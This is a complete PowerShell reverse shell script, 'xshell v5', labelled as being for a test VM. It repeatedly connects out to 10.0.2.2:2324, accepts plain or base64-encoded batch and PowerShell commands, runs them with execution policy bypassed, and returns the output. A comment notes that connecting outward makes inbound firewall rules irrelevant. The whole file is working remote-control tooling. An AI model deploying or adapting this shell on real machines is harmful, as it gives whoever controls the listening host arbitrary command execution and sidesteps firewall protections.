# xshell v5 - reverse-connect TCP command shell. Test VM only.
# Connects OUT to host (10.0.2.2:2324) so inbound firewall rules are irrelevant.
# Protocol: banner XSHELL5-READY, then lines: B64:<b64 batch> | PS64:<b64 ps1> | plain cmd | quit
# Response: output text, then ===EOF===
$ErrorActionPreference = "Continue"
function XLog($msg) {
    try { [System.IO.File]::AppendAllText("$env:USERPROFILE\xshell5.log", "$(Get-Date -Format o) $msg`r`n") } catch {}
}
function Serve($client) {
    $stream = $client.GetStream()
    $enc = New-Object System.Text.ASCIIEncoding
    $writer = New-Object System.IO.StreamWriter -ArgumentList $stream, $enc
    $writer.AutoFlush = $true
    $reader = New-Object System.IO.StreamReader -ArgumentList $stream, $enc
    $writer.WriteLine("XSHELL5-READY")
    while ($client.Connected) {
        $line = $null
        try { $line = $reader.ReadLine() } catch { break }
        if ($null -eq $line) { break }
        if ($line -eq "quit") { break }
        XLog ("cmd-len " + $line.Length)
        $out = ""
        if ($line.StartsWith("B64:")) {
            try {
                $bytes = [System.Convert]::FromBase64String($line.Substring(4))
                [System.IO.Directory]::CreateDirectory("$env:USERPROFILE\ctrl") | Out-Null
                [System.IO.File]::WriteAllBytes("$env:USERPROFILE\ctrl\exec.cmd", $bytes)
                $out = cmd /c "$env:USERPROFILE\ctrl\exec.cmd" 2>&1 | Out-String
            } catch {
                $out = "ERR: " + $_.Exception.Message
            }
        } elseif ($line.StartsWith("PS64:")) {
            try {
                $pbytes = [System.Convert]::FromBase64String($line.Substring(5))
                [System.IO.Directory]::CreateDirectory("$env:USERPROFILE\ctrl") | Out-Null
                [System.IO.File]::WriteAllBytes("$env:USERPROFILE\ctrl\exec.ps1", $pbytes)
                $out = powershell -NoProfile -ExecutionPolicy Bypass -File "$env:USERPROFILE\ctrl\exec.ps1" 2>&1 | Out-String
            } catch {
                $out = "ERR: " + $_.Exception.Message
            }
        } else {
            try { $out = cmd /c $line 2>&1 | Out-String } catch { $out = "ERR: plain-exec" }
        }
        try { $writer.WriteLine($out); $writer.WriteLine("===EOF===") } catch { break }
    }
}
XLog "xshell5-start"
while ($true) {
    $client = $null
    try {
        $client = New-Object System.Net.Sockets.TcpClient
        $ar = $client.BeginConnect("10.0.2.2", 2324, $null, $null)
        $ok = $ar.AsyncWaitHandle.WaitOne(5000)
        if (-not $ok) { $client.Close(); throw "connect-timeout" }
        $client.EndConnect($ar)
        $client.NoDelay = $true
        XLog "connected"
        Serve $client
        XLog "session-end"
    } catch {
        XLog ("conn-fail " + $_.Exception.Message)
    }
    if ($null -ne $client) { try { $client.Close() } catch {} }
    Start-Sleep -Seconds 3
}
